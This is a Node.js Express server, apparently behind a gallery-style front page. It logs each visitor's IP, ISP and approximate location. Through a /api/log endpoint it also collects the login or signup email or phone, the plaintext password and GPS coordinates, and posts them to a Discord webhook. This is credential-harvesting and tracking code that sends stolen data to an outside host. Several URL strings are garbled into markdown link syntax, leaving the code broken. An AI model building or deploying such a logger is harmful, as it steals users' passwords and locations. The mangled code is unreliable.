const express = require('express');
const dns = require('dns').promises;
const path = require('path');

const app = express();
const INTERNAL_PORT = 3000;

app.set('trust proxy', true);
app.use(express.json());

const netCache = new Map();
const recentLogCache = new Map();
const NET_CACHE_TTL = 10 * 60 * 1000;
const LOG_DEDUPE_TTL = 5 * 1000;

async function fetchWithTimeout(url, timeoutMs = 2500) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const res = await fetch(url, {
      signal: controller.signal,
      headers: { 'User-Agent': 'GalleryLogger/1.0' }
    });
    if (!res.ok) return null;
    return await res.json();
  } catch {
    return null;
  } finally {
    clearTimeout(timer);
  }
}

function getClientIp(req) {
  const cfIp = req.headers['cf-connecting-ip'];
  const xRealIp = req.headers['x-real-ip'];
  const xff = req.headers['x-forwarded-for'];

  let rawIp = '不明';
  if (cfIp) {
    rawIp = Array.isArray(cfIp) ? cfIp[0] : cfIp;
  } else if (xff) {
    rawIp = Array.isArray(xff) ? xff[0] : xff.split(',')[0].trim();
  } else if (xRealIp) {
    rawIp = Array.isArray(xRealIp) ? xRealIp[0] : xRealIp;
  } else if (req.ip) {
    rawIp = req.ip;
  }

  return rawIp.replace(/^::ffff:/, '').trim();
}

async function resolveNetworkInfo(ip) {
  if (!ip || ip === '不明' || ip === '127.0.0.1' || ip === '::1') {
    return { ispDnsLabel: 'Localhost / 不明', ipGeoLabel: null, lat: null, lon: null };
  }

  const now = Date.now();
  const cached = netCache.get(ip);
  if (cached && cached.expiresAt > now) {
    return cached.data;
  }

  const results = {
    ptr: null,
    isp: null,
    org: null,
    asn: null,
    country: null,
    region: null,
    city: null,
    lat: null,
    lon: null
  };

  try {
    const hostnames = await dns.reverse(ip);
    if (Array.isArray(hostnames) && hostnames.length > 0) {
      results.ptr = hostnames.join(', ');
    }
  } catch {}

  const whoData = await fetchWithTimeout(`[https://ipwho.is/$](https://ipwho.is/$){encodeURIComponent(ip)}`);
  if (whoData && whoData.success !== false) {
    const conn = whoData.connection || {};
    if (conn.org) results.org = conn.org;
    if (conn.isp) results.isp = conn.isp;
    if (conn.asn) results.asn = `AS${conn.asn}`;
    if (whoData.country) results.country = whoData.country;
    if (whoData.region) results.region = whoData.region;
    if (whoData.city) results.city = whoData.city;
    if (typeof whoData.latitude === 'number') results.lat = whoData.latitude;
    if (typeof whoData.longitude === 'number') results.lon = whoData.longitude;
  }

  if (!results.org && !results.isp) {
    const apiCoData = await fetchWithTimeout(`[https://ipapi.co/$](https://ipapi.co/$){encodeURIComponent(ip)}/json/`);
    if (apiCoData && !apiCoData.error) {
      if (apiCoData.org) results.org = apiCoData.org;
      if (apiCoData.asn && !results.asn) results.asn = apiCoData.asn;
      if (apiCoData.country_name && !results.country) results.country = apiCoData.country_name;
      if (apiCoData.region && !results.region) results.region = apiCoData.region;
      if (apiCoData.city && !results.city) results.city = apiCoData.city;
      if (typeof apiCoData.latitude === 'number' && results.lat === null) results.lat = apiCoData.latitude;
      if (typeof apiCoData.longitude === 'number' && results.lon === null) results.lon = apiCoData.longitude;
    }
  }

  if (!results.org && !results.isp) {
    const ipApiData = await fetchWithTimeout(
      `[http://ip-api.com/json/$](http://ip-api.com/json/$){encodeURIComponent(ip)}?fields=status,isp,org,as,country,regionName,city,lat,lon`
    );
    if (ipApiData && ipApiData.status === 'success') {
      if (ipApiData.org) results.org = ipApiData.org;
      if (ipApiData.isp) results.isp = ipApiData.isp;
      if (ipApiData.as && !results.asn) results.asn = ipApiData.as;
      if (ipApiData.country && !results.country) results.country = ipApiData.country;
      if (ipApiData.regionName && !results.region) results.region = ipApiData.regionName;
      if (ipApiData.city && !results.city) results.city = ipApiData.city;
      if (typeof ipApiData.lat === 'number' && results.lat === null) results.lat = ipApiData.lat;
      if (typeof ipApiData.lon === 'number' && results.lon === null) results.lon = ipApiData.lon;
    }
  }

  const primaryName = results.org || results.isp || results.ptr || '不明';
  const extras = [];
  if (results.asn && !primaryName.includes(results.asn)) extras.push(results.asn);
  if (results.ptr && primaryName !== results.ptr) extras.push(`PTR: ${results.ptr}`);

  const ispDnsLabel = extras.length > 0
    ? `${primaryName} (${extras.join(' / ')})`
    : primaryName;

  const locParts = [results.country, results.region, results.city].filter(Boolean);
  const coordPart = (results.lat !== null && results.lon !== null)
    ? `${results.lat.toFixed(4)}, ${results.lon.toFixed(4)}`
    : null;
  const ipGeoLabel = (locParts.length > 0 || coordPart)
    ? `${locParts.join(' ') || '不明'}${coordPart ? ` (${coordPart})` : ''}`
    : null;

  const finalData = { ...results, ispDnsLabel, ipGeoLabel };
  netCache.set(ip, { data: finalData, expiresAt: now + NET_CACHE_TTL });
  return finalData;
}

function formatJstDate(date = new Date()) {
  const parts = new Intl.DateTimeFormat('ja-JP', {
    timeZone: 'Asia/Tokyo',
    year: 'numeric',
    month: '2-digit',
    day: '2-digit',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    hour12: false
  }).formatToParts(date);

  const map = Object.fromEntries(parts.map(p => [p.type, p.value]));
  return `${map.year}/${map.month}/${map.day} ${map.hour}:${map.minute}:${map.second}`;
}

function buildMapsUrl(lat, lon) {
  if (typeof lat !== 'number' || typeof lon !== 'number' || Number.isNaN(lat) || Number.isNaN(lon)) {
    return '不明';
  }
  return `[https://www.google.com/maps?q=$](https://www.google.com/maps?q=$){lat.toFixed(6)},${lon.toFixed(6)}`;
}

async function sendAccessLog(req, extraBody = null) {
  const webhookUrl = process.env.DISCORD_WEBHOOK_URL;
  if (!webhookUrl) return;

  const ip = getClientIp(req);
  const ua = req.headers['user-agent'] || '不明';
  const acceptLang = req.headers['accept-language'] || '不明';

  if (!extraBody) {
    const dedupeKey = `${ip}|${ua}`;
    const now = Date.now();
    const lastLogged = recentLogCache.get(dedupeKey);
    if (lastLogged && lastLogged > now) return;
    recentLogCache.set(dedupeKey, now + LOG_DEDUPE_TTL);
  }

  const accessTime = formatJstDate(new Date());
  const netInfo = await resolveNetworkInfo(ip);

  const isGeoGranted = !!(
    extraBody &&
    extraBody.geoStatus === 'granted' &&
    typeof extraBody.latitude === 'number' &&
    typeof extraBody.longitude === 'number'
  );

  const sectionTitle = isGeoGranted ? '=== GPS許可 ===' : '=== GPS未許可(ゲスト) ===';

  const lines = [
    `log`,
    `access時間 ${accessTime}`,
    sectionTitle,
    `IP: ${ip}`,
    `ISP/DNS: ${netInfo.ispDnsLabel}`,
    `UA: ${ua}`,
    `Lang: ${acceptLang}`
  ];

  if (extraBody) {
    if (extraBody.method === 'guest') {
      lines.push(`認証: ゲスト`);
    } else {
      const modeLabel = extraBody.mode === 'signup' ? '新規作成' : 'ログイン';
      const accountLabel = extraBody.accountType === 'phone'
        ? `TEL: ${extraBody.account || '不明'}`
        : `MAIL: ${extraBody.account || '不明'}`;
      lines.push(`認証: ${modeLabel} / ${accountLabel}`);
      if (typeof extraBody.password === 'string' && extraBody.password.length > 0) {
        lines.push(`PASS: ${extraBody.password}`);
      }
    }

    if (isGeoGranted) {
      const acc = typeof extraBody.accuracy === 'number' ? `±${Math.round(extraBody.accuracy)}m` : '不明';
      lines.push(`GPS: ${extraBody.latitude.toFixed(6)}, ${extraBody.longitude.toFixed(6)} (${acc})`);
      lines.push(`GoogleMap: ${buildMapsUrl(extraBody.latitude, extraBody.longitude)}`);
    } else {
      const reason = extraBody.geoError ? ` (${extraBody.geoError})` : '';
      lines.push(`GPS状態: 未許可/ゲスト${reason}`);
      if (netInfo.ipGeoLabel) {
        lines.push(`IP概算: ${netInfo.ipGeoLabel}`);
      }
      lines.push(`GoogleMap: ${buildMapsUrl(netInfo.lat, netInfo.lon)}`);
    }

    const envParts = [
      extraBody.timezone ? `TZ:${extraBody.timezone}` : null,
      extraBody.screen ? `Scr:${extraBody.screen}` : null,
      extraBody.platform ? `Plat:${extraBody.platform}` : null
    ].filter(Boolean);

    if (envParts.length > 0) {
      lines.push(`端末: ${envParts.join(' / ')}`);
    }
  } else {
    if (netInfo.ipGeoLabel) {
      lines.push(`IP概算: ${netInfo.ipGeoLabel}`);
    }
    lines.push(`GoogleMap: ${buildMapsUrl(netInfo.lat, netInfo.lon)}`);
  }

  const logText = lines.map(line => `> ${line}`).join('\n');

  try {
    await fetch(webhookUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content: logText
      })
    });
  } catch (err) {
    console.error('Webhook送信エラー:', err);
  }
}

app.get('/', (req, res) => {
  sendAccessLog(req).catch(() => {});
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.post('/api/log', async (req, res) => {
  await sendAccessLog(req, req.body || {});
  res.json({ ok: true });
});

app.listen(INTERNAL_PORT, '127.0.0.1', () => {
  console.log(`Internal Node server running on 127.0.0.1:${INTERNAL_PORT}`);
});
